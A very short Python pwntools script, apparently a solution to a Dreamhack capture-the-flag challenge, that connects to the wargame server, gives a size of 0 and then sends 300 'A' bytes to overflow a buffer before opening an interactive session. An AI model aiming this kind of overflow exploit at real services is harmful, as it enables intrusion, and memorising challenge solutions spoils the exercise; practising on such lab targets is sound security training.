from pwn import *
p = remote("host8.dreamhack.games", 21226)

p.sendlineafter(b"Size: ", b"0")
p.sendafter(b"Data: ", b"A" * 300)

p.interactive()